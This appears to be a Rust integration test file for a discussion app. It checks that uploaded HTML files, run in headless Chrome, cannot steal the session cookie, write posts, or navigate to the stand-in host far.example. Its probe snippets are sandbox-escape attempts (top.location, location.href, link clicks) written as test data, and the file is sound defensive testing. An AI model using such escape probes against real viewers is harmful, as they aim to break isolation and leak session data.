                    "{name} needs {browser} and node: {missing}; YARD_REQUIRE_BROWSERS=1 is set"
                );
                // Straight to stderr: `eprintln!` is captured, and a passing test's capture is dropped.
                let _ = writeln!(std::io::stderr(), "{name}: {browser} skipped: {missing}");
            }
        }
    }
}

/// [`an_html_file_runs_in_the_viewer_and_reaches_nothing`] in one browser,
/// `browser` (its name) at `chrome`, driven by `node`.
fn reaches_nothing_in(browser: &str, chrome: &Path, node: &Path) {
    let (world, phone) = enrolled_with(&format!("files-browser-{browser}"), false);
    let session = phone.session.clone();
    let ways = [
        (
            "top",
            "try { top.location = 'http://far.example/top'; } catch (e) {}",
        ),
        ("frame", "document.getElementById('link').click();"),
        ("frame", "location.href = 'http://far.example/self';"),
    ];
    let ids: Vec<i64> = ways
        .iter()
        .enumerate()
        .map(|(n, (_, leave))| uploaded(&world, &session, &format!("probe{n}.html"), &probe(leave)))
        .collect();
    thread(&world, &session, &ids);
    let files: Vec<String> = ids
        .iter()
        .zip(ways)
        .map(|(id, (way, _))| format!("{id}:{way}"))
        .collect();
    let before = topics_count(&world);

    let work = world.dir.join("browser");
    std::fs::create_dir_all(&work).unwrap();
    let script = work.join("files_browser.js");
    std::fs::write(&script, include_str!("files_browser.js")).unwrap();
    std::fs::write(
        work.join("chrome_start.js"),
        include_str!("../../../../console/chrome_start.js"),
    )
    .unwrap();
    std::fs::write(
        work.join("ready_file.js"),
        include_str!("../../../../console/ready_file.js"),
    )
    .unwrap();
    let base = format!("http://{}", world.addr);
    let child = crate::testing::command(node)
        .arg(&script)
        .arg(chrome)
        .args([&base, &session, &files.join(",")])
        .arg(&work)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    let output = std::thread::spawn(move || child.wait_with_output());
    // Each file's blocked loads are reported, and the one row a file keeps
    // a minute names a host it was blocked from. That is far.example or the
    // console's own address (its read and write), whichever report the
    // console stores first: they arrive together on their own connections,
    // in no fixed order (t-479). Wait for every file's row while Chrome still
    // runs, not a fixed time: the script holds the browser open until the
    // `release` file appears, because killing it drops reports not yet sent.
    let console = world.addr.ip().to_string();
    // The browser script has its own timeout. Do not release it on a shorter
    // deadline: two startup attempts can consume 40 seconds before reports.
    let blocked = wait_for_blocked_rows(
        &ids,
        || {
            audited(&world, crate::store::FILE_BLOCKED)
                .iter()
                .map(|subject| serde_json::from_str(subject).unwrap())
                .collect()
        },
        || output.is_finished(),
        || std::thread::sleep(Duration::from_millis(50)),
    );
    std::fs::write(work.join("release"), "").unwrap();
    let out = output.join().unwrap().unwrap();
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(out.status.success(), "{browser}: {stderr}");
    let seen: Value = serde_json::from_slice(&out.stdout).unwrap();

    let reports = seen["reports"].as_array().unwrap();
    assert_eq!(
        reports.len(),
        3,
        "{browser}: each file ran and reported: {seen}"
    );
    for report in reports {
        assert_eq!(report["ran"], json!(true), "{report}");
        assert_eq!(
            report["listed"],
            json!(true),
            "a listed host's script loads: {report}"
        );
        let cookie = report["cookie"].as_str().unwrap();
        assert!(
            !cookie.contains(&session),
            "it reads no console cookie: {report}"
        );
        assert_eq!(
            report["read"],
            json!("refused"),
            "a console read gives it nothing: {report}"
        );
        assert_eq!(
            report["write"],
            json!("refused"),
            "its write is refused: {report}"
        );
        assert_eq!(report["far"], json!("refused"), "{report}");
        assert_eq!(report["open"], json!("refused"), "{report}");
    }
    assert_eq!(
        seen["far"],
        json!([]),
        "{browser}: nothing reached the unlisted host: {seen}"
    );
    // A blocked frame navigation (by link or the frame's address) still
    // opens a speculative connection that carries no byte: Chrome's, before
    // the viewer's frame-src stops it. Only those may appear.
    let bare = seen["bare"].as_array().unwrap();
    assert!(
        bare.iter().all(|phase| phase != "file 0"),
        "only a frame navigation opens a bare connection: {seen}"
    );
    assert_eq!(
        topics_count(&world),
        before,
        "no form or fetch wrote a post"
    );
    for id in &ids {
        let row: Vec<&Value> = blocked
            .iter()
            .filter(|row| row["file"] == json!(id))
            .collect();
        assert_eq!(
            row.len(),
            1,
            "{browser}: file {id}'s blocked loads are reported once: {blocked:?}"
        );
        let host = row[0]["host"].as_str().unwrap_or_default();
        assert!(
            host == "far.example" || host == console,
            "{browser}: file {id}'s report names a host it was blocked from: {blocked:?}"
        );
    }
}

fn wait_for_blocked_rows(
    ids: &[i64],
    mut read: impl FnMut() -> Vec<Value>,
    mut finished: impl FnMut() -> bool,
    mut wait: impl FnMut(),
) -> Vec<Value> {
    loop {
        let rows = read();
        let all = ids
            .iter()
            .all(|id| rows.iter().any(|row| row["file"] == json!(id)));
        if all || finished() {
            return rows;
        }
        wait();
    }
}

#[test]
fn blocked_reports_can_arrive_after_a_slow_browser_retry() {
    let elapsed = std::cell::Cell::new(0);
    let rows = wait_for_blocked_rows(
        &[42],
        || {
            if elapsed.get() >= 45 {
                vec![json!({"file": 42})]
            } else {
                vec![]
            }
        },
        || false,
        || elapsed.set(elapsed.get() + 1),
    );
    assert_eq!(rows, vec![json!({"file": 42})]);
}

#[test]
fn an_answer_with_a_refused_file_is_refused_whole_and_leaves_the_question_open() {
    let (world, phone) = enrolled_with("files-answer", false);
    let s = &phone.session;
    let question = super::writes::root(
        &world,
        "surveyor",
        "owner",
        crate::store::PostKind::Question,
        super::topics::Q95,
    );
    let path = format!("/api/questions/{question}/answer");
    let (code, reply) = write(
        &world,
        s,
        &path,
        &json!({ "option": "A", "files": [999_999] }),
    );
    assert_eq!(
        (code.as_str(), &reply["error"]),
        ("400", &json!("files")),
        "{reply}"
    );
    let open = world.store.topic(question).unwrap();
    assert!(open.open, "the question stays open");
    assert!(open.replies.is_empty(), "no answer was written");
    // The same answer with its file is taken, and the file is on the answer.
    let shot = uploaded(&world, s, "shot.png", &png(64, 64));
    let (code, reply) = write(&world, s, &path, &json!({ "option": "A", "files": [shot] }));
    assert_eq!(code, "200", "{reply}");
    let read = topic(&world, s, question);
    assert_eq!(read["posts"][1]["files"][0]["id"], shot);
}

#[test]
fn tool_discovery_skips_a_file_that_is_not_executable() {
    use std::os::unix::fs::PermissionsExt;
    let dir = crate::testing::temp_path("find-tool");
    std::fs::create_dir_all(&dir).unwrap();
    let plain = dir.join("plain");
    let runs = dir.join("runs");
    std::fs::write(&plain, "x").unwrap();
    std::fs::write(&runs, "x").unwrap();
    std::fs::set_permissions(&plain, std::fs::Permissions::from_mode(0o644)).unwrap();
    std::fs::set_permissions(&runs, std::fs::Permissions::from_mode(0o755)).unwrap();
    assert!(!is_executable(&plain));
    assert!(is_executable(&runs));
    std::fs::remove_dir_all(&dir).unwrap();
}

/// A tool path that is not UTF-8 would reach node mangled; discovery passes
/// it over for the next place instead of returning it.
#[test]
fn a_tool_path_that_is_not_utf8_is_passed_over() {
    use std::os::unix::ffi::OsStrExt;
    use std::os::unix::fs::PermissionsExt;
    let dir = crate::testing::temp_path("find-tool");
    std::fs::create_dir_all(&dir).unwrap();
    // Never created: macOS refuses a non-UTF-8 file name, and find_tool
    // must pass the candidate over before it asks the filesystem anything.
    let bad = dir.join(std::ffi::OsStr::from_bytes(b"tool\xff"));
    let good = dir.join("tool");
    std::fs::write(&good, "").unwrap();
    std::fs::set_permissions(&good, std::fs::Permissions::from_mode(0o755)).unwrap();
    // SAFETY: a unique variable name no other test reads.
    unsafe { std::env::set_var("YARD_TEST_FIND_TOOL", &bad) };
    let found = find_tool("YARD_TEST_FIND_TOOL", &[], &[good.to_str().unwrap()], None);
    std::fs::remove_dir_all(&dir).unwrap();
    assert_eq!(found, Ok(good));
}

/// A `CHROME` that is not UTF-8 is passed over for the next place, as for any
/// tool: discovery falls through without panicking.
#[test]
fn a_chrome_path_that_is_not_utf8_is_passed_over() {
    use std::os::unix::ffi::OsStrExt;
    use std::os::unix::fs::PermissionsExt;
    let dir = crate::testing::temp_path("find-chrome");
    std::fs::create_dir_all(&dir).unwrap();
    // Never created, as above.
    let bad = dir.join(std::ffi::OsStr::from_bytes(b"chrome\xff"));
    let good = dir.join("chrome");
    std::fs::write(&good, "").unwrap();
    std::fs::set_permissions(&good, std::fs::Permissions::from_mode(0o755)).unwrap();
    // SAFETY: a unique variable name no other test reads.
    unsafe { std::env::set_var("YARD_TEST_FIND_CHROME", &bad) };
    let found = find_tool(
        "YARD_TEST_FIND_CHROME",
        &[],
        &[good.to_str().unwrap()],
        None,
    );
    let none = find_tool("YARD_TEST_FIND_CHROME", &[], &[], None);
    std::fs::remove_dir_all(&dir).unwrap();
    assert_eq!(found, Ok(good));
    assert!(none.is_err());
}

/// A thread row carries its root's files, as `posts[].files` does (t-775).
#[test]
fn a_thread_row_carries_its_roots_files() {
    let (world, phone) = enrolled_with("files-root-row", false);
    let s = &phone.session;
    let image = uploaded(&world, s, "shot.png", &png(320, 240));
    let root = thread(&world, s, &[image]);
    let (head, body) = call(&world, Some(s), "GET", "/api/topics?state=any", "", b"");
    assert_eq!(status(&head), "200", "{head}");
    let list: Value = serde_json::from_slice(&body).unwrap();
    let row = list["topics"]
        .as_array()
        .unwrap()
        .iter()
        .find(|row| row["id"] == root)
        .expect("the thread's row");
    assert_eq!(row["root_files"][0]["id"], image, "row: {row}");
    assert_eq!(row["root_files"][0]["kind"], "png");
}
